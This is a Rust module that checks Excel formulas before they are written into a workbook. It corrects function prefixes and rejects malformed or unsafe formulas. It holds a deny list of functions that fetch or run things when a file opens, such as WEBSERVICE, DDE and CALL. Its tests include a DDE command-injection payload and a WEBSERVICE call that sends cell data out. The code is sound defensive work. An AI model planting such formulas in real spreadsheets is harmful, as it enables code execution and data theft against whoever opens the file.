//! A check of Excel formulas.
//!
//! One formula that Excel cannot read makes it call the whole workbook damaged
//! and offer to "repair" it. So a formula is only written as one if its shape is
//! right; otherwise the cell keeps it as text.

#[derive(Debug, Clone, PartialEq, Eq)]
pub(super) struct Formula {
    /// Without the `=`, and with the names Excel uses inside files.
    pub text: String,
    /// It works on whole ranges, so it has to be stored as an array formula.
    pub array: bool,
}

/// These load something from outside when the workbook is opened, or run
/// something. A document written from text the agent has read must not do that.
const REFUSED: &[&str] = &[
    "WEBSERVICE", "IMAGE", "RTD", "CALL", "REGISTER", "REGISTER.ID", "EXEC", "DDE", "DDEAUTO", "IMPORTDATA",
    "IMPORTXML", "IMPORTHTML", "IMPORTFEED", "IMPORTRANGE", "STOCKHISTORY", "COPILOT",
];

/// Functions that are newer than the file format carry a prefix in it.
/// Without the prefix Excel shows `#NAME?`.
const PREFIXED: &[&str] = &[
    "IFS", "SWITCH", "CONCAT", "TEXTJOIN", "MAXIFS", "MINIFS", "IFNA", "XOR", "DAYS", "ISOWEEKNUM", "NUMBERVALUE",
    "XLOOKUP", "XMATCH", "LET", "LAMBDA", "ISFORMULA", "FORMULATEXT", "SHEET", "SHEETS", "UNICHAR", "UNICODE",
    "STDEV.S", "STDEV.P", "VAR.S", "VAR.P", "MODE.SNGL", "MODE.MULT", "RANK.EQ", "RANK.AVG", "PERCENTILE.INC",
    "PERCENTILE.EXC", "QUARTILE.INC", "QUARTILE.EXC", "PERCENTRANK.INC", "PERCENTRANK.EXC", "COVARIANCE.S",
    "COVARIANCE.P", "NORM.DIST", "NORM.INV", "NORM.S.DIST", "NORM.S.INV", "T.TEST", "T.DIST", "T.INV",
    "CHISQ.TEST", "F.TEST", "Z.TEST", "BINOM.DIST", "POISSON.DIST", "EXPON.DIST", "CONFIDENCE.NORM",
    "CONFIDENCE.T", "FORECAST.LINEAR", "FORECAST.ETS", "CEILING.MATH", "FLOOR.MATH", "ARABIC", "BASE", "DECIMAL",
    "COMBINA", "PERMUTATIONA", "PDURATION", "RRI", "TEXTBEFORE", "TEXTAFTER", "VALUETOTEXT", "ARRAYTOTEXT",
];

/// These give back many cells. Inside another function that is fine.
const SPILLING: &[&str] = &[
    "FILTER", "SORT", "SORTBY", "UNIQUE", "SEQUENCE", "RANDARRAY", "TEXTSPLIT", "VSTACK", "HSTACK", "TOCOL", "TOROW",
    "WRAPCOLS", "WRAPROWS", "TAKE", "DROP", "EXPAND", "CHOOSECOLS", "CHOOSEROWS", "BYROW", "BYCOL", "MAP", "SCAN",
    "MAKEARRAY", "TRANSPOSE", "GROUPBY", "PIVOTBY",
];

const MAX_CHARS: usize = 8_192;
const MAX_NESTING: usize = 64;

pub(super) fn check(source: &str) -> Result<Formula, &'static str> {
    let source = source.trim();
    if source.chars().count() > MAX_CHARS {
        return Err("it is too long");
    }
    let chars: Vec<char> = source.chars().collect();
    let mut out = String::with_capacity(source.len());
    let mut array = false;
    // What is open and whether a value has to come next: `(` after the name of a
    // function, `{`, and `g` for brackets that only group.
    let mut open: Vec<char> = Vec::new();
    let mut wants_value = true;
    let mut at = 0;
    while at < chars.len() {
        let c = chars[at];
        match c {
            ' ' | '\n' => {
                out.push(' ');
                at += 1;
            }
            '"' => {
                expect(wants_value)?;
                let end = string_end(&chars, at, '"')?;
                out.extend(&chars[at..end]);
                wants_value = false;
                at = end;
            }
            '(' => {
                expect(wants_value)?;
                open.push('g');
                out.push(c);
                at += 1;
            }
            '{' => {
                expect(wants_value)?;
                open.push('{');
                out.push(c);
                at += 1;
            }
            ')' | '}' => {
                let closes = open.pop();
                let is_right = match closes {
                    // An argument may be left out.
                    Some('(') => c == ')' && (!wants_value || out.trim_end().ends_with(['(', ','])),
                    Some('g') => c == ')' && !wants_value,
                    Some(_) => c == '}' && !wants_value,
                    None => false,
                };
                if !is_right {
                    return Err("its brackets do not match");
                }
                out.push(c);
                wants_value = false;
                at += 1;
            }
            ',' | ';' => {
                if open.is_empty() {
                    return Err("it has a comma outside a function");
                }
                if c == ';' && open.last() != Some(&'{') {
                    return Err("it separates arguments with a semicolon instead of a comma");
                }
                expect(!wants_value || (open.last() == Some(&'(') && out.trim_end().ends_with(['(', ','])))?;
                out.push(c);
                wants_value = true;
                at += 1;
            }
            '+' | '-' => {
                out.push(c);
                wants_value = true;
                at += 1;
            }
            '%' => {
                expect(!wants_value)?;
                out.push(c);
                at += 1;
            }
            '*' | '/' | '^' | '&' | '=' | '<' | '>' => {
                expect(!wants_value)?;
                out.push(c);
                at += 1;
                if (c == '<' && matches!(chars.get(at), Some('=' | '>'))) || (c == '>' && chars.get(at) == Some(&'=')) {
                    out.push(chars[at]);
                    at += 1;
                }
                wants_value = true;
            }
            '#' => {
                expect(wants_value)?;
                let end = (at..chars.len()).find(|i| matches!(chars[*i], '!' | '?')).map(|i| i + 1).or_else(|| {
                    chars[at..].iter().collect::<String>().starts_with("#N/A").then_some(at + 4)
                });
                let end = end.ok_or("it has a '#' Excel does not know")?;
                out.extend(&chars[at..end]);
                wants_value = false;
                at = end;
            }
            c if c.is_ascii_digit() || (c == '.' && chars.get(at + 1).is_some_and(char::is_ascii_digit)) => {
                expect(wants_value)?;
                let end = number_end(&chars, at);
                // `1:3` means whole rows.
                let end = match chars.get(end) {
                    Some(':') => digits_end(&chars, end + 1).ok_or("it has an unfinished range")?,
                    _ => end,
                };
                out.extend(&chars[at..end]);
                wants_value = false;
                at = end;
            }
            c if c.is_alphabetic() || matches!(c, '$' | '_' | '\'') => {
                expect(wants_value)?;
                at = name(&chars, at, &mut out, &mut open, &mut array, &mut wants_value)?;
            }
            '[' | ']' => return Err("it refers to another workbook or a named table"),
            _ => return Err("it has a sign Excel does not allow there"),
        }
        if open.len() > MAX_NESTING {
            return Err("its functions are nested too deeply");
        }
    }
    if !open.is_empty() || wants_value {
        return Err("it is not complete");
    }
    let first = source.split('(').next().unwrap_or_default().to_ascii_uppercase();
    if SPILLING.contains(&first.as_str()) {
        return Err("its result fills several cells; put the values there instead");
    }
    Ok(Formula { text: out, array })
}

fn expect(is_right: bool) -> Result<(), &'static str> {
    if is_right {
        Ok(())
    } else {
        Err("a value or a sign is missing in it")
    }
}

/// Where a quoted text ends. The quote itself is doubled inside.
fn string_end(chars: &[char], at: usize, quote: char) -> Result<usize, &'static str> {
    let mut end = at + 1;
    while end < chars.len() {
        if chars[end] == quote {
            if chars.get(end + 1) != Some(&quote) {
                return Ok(end + 1);
            }
            end += 1;
        }
        end += 1;
    }
    Err("a quotation mark is missing in it")
}

fn digits_end(chars: &[char], mut at: usize) -> Option<usize> {
    if chars.get(at) == Some(&'$') {
        at += 1;
    }
    let length = chars[at.min(chars.len())..].iter().take_while(|c| c.is_ascii_digit()).count();
    (length > 0).then_some(at + length)
}

fn number_end(chars: &[char], mut at: usize) -> usize {
    let digits = |mut at: usize| {
        while chars.get(at).is_some_and(char::is_ascii_digit) {
            at += 1;
        }
        at
    };
    at = digits(at);
    if chars.get(at) == Some(&'.') {
        at = digits(at + 1);
    }
    if matches!(chars.get(at), Some('e' | 'E')) {
        let sign = usize::from(matches!(chars.get(at + 1), Some('+' | '-')));
        let end = digits(at + 1 + sign);
        if end > at + 1 + sign {
            return end;
        }
    }
    at
}

/// Reads a function, a cell, a range, a sheet with a cell, or a name.
fn name(
    chars: &[char],
    start: usize,
    out: &mut String,
    open: &mut Vec<char>,
    array: &mut bool,
    wants_value: &mut bool,
) -> Result<usize, &'static str> {
    let mut at = start;
    if chars[at] == '\'' {
        at = string_end(chars, at, '\'')?;
        if chars.get(at) != Some(&'!') || chars[start..at].contains(&'[') {
            return Err("it refers to a sheet it cannot reach");
        }
    } else {
        while chars.get(at).is_some_and(|c| c.is_alphanumeric() || matches!(c, '_' | '.' | '$')) {
            at += 1;
        }
    }
    if chars.get(at) == Some(&'!') {
        // The sheet, and then a cell in it.
        out.extend(&chars[start..=at]);
        let cell = at + 1;
        if !chars.get(cell).is_some_and(|c| c.is_alphanumeric() || *c == '$') {
            return Err("it has an unfinished cell");
        }
        at = cell;
        while chars.get(at).is_some_and(|c| c.is_alphanumeric() || *c == '$') {
            at += 1;
        }
        out.extend(&chars[cell..at]);
        return range(chars, at, out, wants_value);
    }
    let word: String = chars[start..at].iter().collect();
    if chars.get(at) == Some(&'(') {
        let function = word.to_ascii_uppercase();
        let function = function.trim_start_matches("_XLFN.").trim_start_matches("_XLWS.");
        if function.is_empty() || !function.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_')) {
            return Err("it has a function Excel does not know");
        }
        if REFUSED.contains(&function) {
            return Err("it would load or run something from outside when the file is opened");
        }
        if SPILLING.contains(&function) {
            *array = true;
        }
        match function {
            "FILTER" | "SORT" => out.push_str("_xlfn._xlws."),
            "TRANSPOSE" => {}
            _ if PREFIXED.contains(&function) || SPILLING.contains(&function) => out.push_str("_xlfn."),
            _ => {}
        }
        if matches!(function, "LET" | "LAMBDA") {
            // Their variables need a prefix of their own in the file.
            return Err("LET and LAMBDA are not supported; write the formula without them");
        }
        out.push_str(function);
        out.push('(');
        open.push('(');
        *wants_value = true;
        return Ok(at + 1);
    }
    if word.contains('$') && !is_cell(&word) {
        return Err("it has an unfinished cell");
    }
    out.push_str(&word);
    range(chars, at, out, wants_value)
}

/// The part of `A1:B2` after the first cell, if there is one.
fn range(chars: &[char], at: usize, out: &mut String, wants_value: &mut bool) -> Result<usize, &'static str> {
    *wants_value = false;
    if chars.get(at) != Some(&':') {
        return Ok(at);
    }
    let mut end = at + 1;
    while chars.get(end).is_some_and(|c| c.is_alphanumeric() || *c == '$') {
        end += 1;
    }
    let last: String = chars[at + 1..end].iter().collect();
    if !is_cell(&last) {
        return Err("it has an unfinished range");
    }
    out.push(':');
    out.push_str(&last);
    Ok(end)
}

/// `A1`, `$A$1`, a column as in `A:A` or a row as in `1:1`.
fn is_cell(text: &str) -> bool {
    let text = text.strip_prefix('$').unwrap_or(text);
    let letters = text.bytes().take_while(u8::is_ascii_alphabetic).count();
    let rest = text[letters..].strip_prefix('$').unwrap_or(&text[letters..]);
    letters <= 3 && (letters > 0 || !rest.is_empty()) && rest.bytes().all(|b| b.is_ascii_digit())
}

#[cfg(test)]
mod tests {
    use super::*;

    fn text(source: &str) -> String {
        check(source).unwrap_or_else(|e| panic!("{source}: {e}")).text
    }

    #[test]
    fn good_formulas_pass_and_new_functions_get_their_prefix() {
        for source in [
            "SUM(A1:B2)", "A1*2+B$2%", "-A1", "IF(A1>=2,\"a \"\"b\"\"\",\"\")", "'My sheet'!A1+Data!$B$2:C4", "SUM(A:A)",
            "SUM(1:3)", "NOW()", "IF(A1,,1)", "1.5E-3*A1", "SUM({1,2;3,4})", "IFERROR(A1/B1,#N/A)", "A1<>B1", "Total*2",
            "VLOOKUP(A1,Data!A:C,2,FALSE)",
        ] {
            assert_eq!(text(source), source);
        }
        assert_eq!(text("xlookup(A1,B:B,C:C)"), "_xlfn.XLOOKUP(A1,B:B,C:C)");
        assert_eq!(text("STDEV.S(A1:A9)"), "_xlfn.STDEV.S(A1:A9)");
        let sum = check("SUM(FILTER(A1:A9,B1:B9>1))").unwrap();
        assert_eq!(sum.text, "SUM(_xlfn._xlws.FILTER(A1:A9,B1:B9>1))");
        assert!(sum.array);
    }

    #[test]
    fn anything_that_would_damage_the_file_is_refused() {
        for source in [
            "", "SUM(A1", "SUM(A1))", "A1+", "A1 B1", "\"open", "SUM(A1;B1)", "A1:", "A1,B1", "[Book.xlsx]Sheet!A1",
            "'[Book.xlsx]Sheet'!A1", "Table[Column]", "A1**2", "()", "(,A1)", "{1,2", "{1,,2}", "SUM(A1+)", "SUM(A1+,2)", "(A1}", "UNIQUE(A1:A9)", "LET(x,1,x)", "A1 ? 2", "@A1",
            "cmd|' /C calc'!A0",
        ] {
            assert!(check(source).is_err(), "{source}");
        }
    }

    #[test]
    fn functions_that_reach_outside_are_refused() {
        for source in ["WEBSERVICE(\"http://x\"&A1)", "1+webservice(A1)", "_xlfn.WEBSERVICE(A1)", "IMAGE(A1)", "RTD(1,2)", "CALL(1)"] {
            assert_eq!(check(source), Err("it would load or run something from outside when the file is opened"), "{source}");
        }
    }
}
